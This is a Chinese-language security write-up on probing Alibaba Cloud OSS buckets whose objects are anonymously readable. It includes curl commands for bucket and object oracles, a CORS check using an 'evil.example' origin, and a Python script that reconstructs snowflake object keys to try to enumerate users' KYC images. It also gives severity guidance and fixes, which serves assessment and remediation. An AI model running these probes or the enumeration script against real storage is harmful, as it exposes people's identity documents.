# 阿里云 OSS「对象级 public-read + 桶级私有 + CORS 通配」判定与利用边界

> 基础三态判据（桶私有 / 对象 public-read / NoSuchKey oracle）见
> kb: oss-bucket-list-denied-getobject-anon-key-oracle-chat-images（#39573）、
> kb: aliyun-oss-anon-getobject-nosuchkey-apkdownloadforbidden-byp（#8514）。
> 本条只记增量：CORS 通配取证 + 雪花 key 可预测性实测阴性。

## 1. 前置条件
- 公网 HTTPS 可直连 `<BUCKET>.oss-accelerate.aliyuncs.com`（区域端点 `<BUCKET>.oss-<region>.aliyuncs.com` 一并试）。
- 零凭据：不需要 AK/SK、Cookie、签名 URL。
- **必须绕本机代理**：`curl --noproxy '*'`；python requests `trust_env=False`、`verify=False`。
  否则代理/TUN 的 fake-IP 页会给出假 200 或假 403，本类探测的头号假阳性来源。

## 2. 判据三步

### 2.1 桶级（期望全 403，这是“桶私有”的证据，不是结论）
```bash
B=https://<BUCKET>.oss-accelerate.aliyuncs.com
for q in "?list-type=2&max-keys=1000" "?prefix=wallet/" "?acl" "?policy" "?cors" "?versions" "?location"; do
  printf '%s -> ' "$q"
  curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' "$B/$q"
done
# 实测：全部 403 AccessDenied "The bucket you access does not belong to you."
# 注意区分：NoSuchBucket = 桶不存在；AccessDenied = 桶存在但私有。
```

### 2.2 对象级 oracle（关键一步）
```bash
# 随机不存在 key
curl -s --noproxy '*' "https://<BUCKET>.oss-accelerate.aliyuncs.com/wallet/service/zzz-not-exist-7f3a91.png"
# → HTTP 404，<Code>NoSuchKey</Code> The specified key does not exist.
#   ⇒ 匿名 GetObject 被放行（若对象级私有会回 403 AccessDenied）
```

### 2.3 已知 key 取证（HEAD + Range，避免整包下载）
```bash
curl -sI --noproxy '*' "https://<BUCKET>.oss-accelerate.aliyuncs.com/wallet/realName/tourists/20261119/<id>.png"
# 实测：200；Content-Type: image/png；Content-Length: 104；Last-Modified: 2026-11-19 07:25:47 GMT

curl -s --noproxy '*' -r 0-63 "https://<BUCKET>.oss-accelerate.aliyuncs.com/<KEY>" | xxd | head -4
# 206 + 89504E47...IHDR ⇒ 真 PNG 内容
```

目录形态（本例业务桶）：
```
wallet/realName/tourists/<yyyymmdd>/<yyyymmdd>-<snowflake>.png   # 实名/KYC
wallet/service/tourists/<yyyymmdd>/<yyyymmdd>-<snowflake>.png    # 客服上传
```
同一桶还承载前端内联的教程视频（`注册和实名教程.mp4` 等 31–39MB），说明是正式业务桶而非测试桶。

## 3. CORS 通配（本条增量）
```bash
curl -s -i --noproxy '*' -X OPTIONS \
  "https://<BUCKET>.oss-accelerate.aliyuncs.com/wallet/realName/tourists/20261119/<id>.png" \
  -H 'Origin: https://evil.example' -H 'Access-Control-Request-Method: GET'
# → 200
#   Access-Control-Allow-Origin: *
#   Access-Control-Allow-Methods: GET, POST, PUT
#   Access-Control-Max-Age: 0
```
含义：只要拿到任一对象 URL，任何第三方站点的 JS 都能跨域读取其内容（无需用户交互）。
风险从“点开链接的人才看到”放大为“URL 落到日志/Referer/分享页即可被批量抓取”。

## 4. key 可预测性：实测阴性（重要定案）
桶内对象名为毫秒级雪花 ID，`<yyyymmdd>-<snowflake>.<ext>`。先按公式反解，再用正控证明 oracle 有效，最后随机采样：
```
ts_ms = epoch + (id >> 22)
id    = ((ts_ms - epoch) << 22) | (machineId << 12) | seq
本例：epoch = 1513872000000，machineId = 96，seq 恒 0
```
```python
# predict.py 核心
import time, requests
s = requests.Session(); s.trust_env = False
BASE = "https://<BUCKET>.oss-accelerate.aliyuncs.com"
EPOCH, MACHINE, SEQ = 1513872000000, 96, 0
def key(prefix, ms):
    sid = ((ms - EPOCH) << 22) | (MACHINE << 12) | SEQ
    d = time.strftime("%Y%m%d", time.gmtime(ms/1000))
    return f"{prefix}/{d}/{d}-{sid}.png"
# 正控：已知 ms 做 ±15ms 连续 30 次 HEAD，应恰在偏移 0 处 200
for off in range(-15, 16):
    r = s.head(BASE + "/" + key("wallet/realName/tourists", KNOWN_MS + off), timeout=10)
    print(off, r.status_code)   # 期望：仅 off==0 为 200
# 采样：随机毫秒 HEAD
import random
hit = sum(s.head(BASE + "/" + key("wallet/realName/tourists", random.randrange(A, B))).status_code == 200
          for _ in range(682))
print("hits:", hit)             # 实测 0/682
```
**结论**：682 次随机毫秒全部 404 NoSuchKey，而正控在已知 ms 上精确命中 ⇒ oracle 有效、key 确实不可猜。
所以本桶**不能**凭公式批量枚举他人 KYC 对象；只有当某个真实对象 URL 从别处泄露（上传接口回显、客服接口、前端 bundle、日志/分享页）时才成立。
不要在没有正控的情况下把“猜中一两个”当成可批量拖库——这是本类最常见的错误定级来源。

## 5. 影响与定级口径
- 已证实：任意匿名访客仅凭 URL 即可永久读取该桶内对象，无需任何凭据、无时效；响应带 CORS `*`，可被任意站点跨域读取。
- 未证实：不可列举、不可写、key 不可预测 ⇒ 本轮未取到任何他人 PII，实际影响是**条件性的**（“任一真实 KYC/客服 URL 泄露即等于永久公开”）。
- 定级建议：配置缺陷本身 medium；一旦拿到成批真实 KYC URL 或可预测 key 的证据，升为 high（PII 数据泄露）。

## 6. 修复方向
- 桶级/对象级统一 private，出图一律走短时效预签名 URL；
- 桶策略显式 deny 匿名 `oss:GetObject`，并移除 CORS 通配（改为业务域名白名单）；
- 上传接口返回的直链改为签名链接，避免“URL 即权限”。